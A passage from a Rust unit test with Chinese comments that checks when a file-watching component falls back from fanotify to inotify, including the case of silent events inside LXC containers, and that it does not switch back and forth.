        // 连续第 2 次仍静默（如 LXC 容器内 fanotify 建得起来但收不到事件），必须回落 inotify
        assert!(!should_prefer_fanotify_on_rebuild(Backend::Fanotify, 1));
        assert!(!should_prefer_fanotify_on_rebuild(Backend::Fanotify, 4));
        // 已切到 inotify 后保持 inotify，不再来回震荡
        assert!(!should_prefer_fanotify_on_rebuild(Backend::Inotify, 0));
    }
}
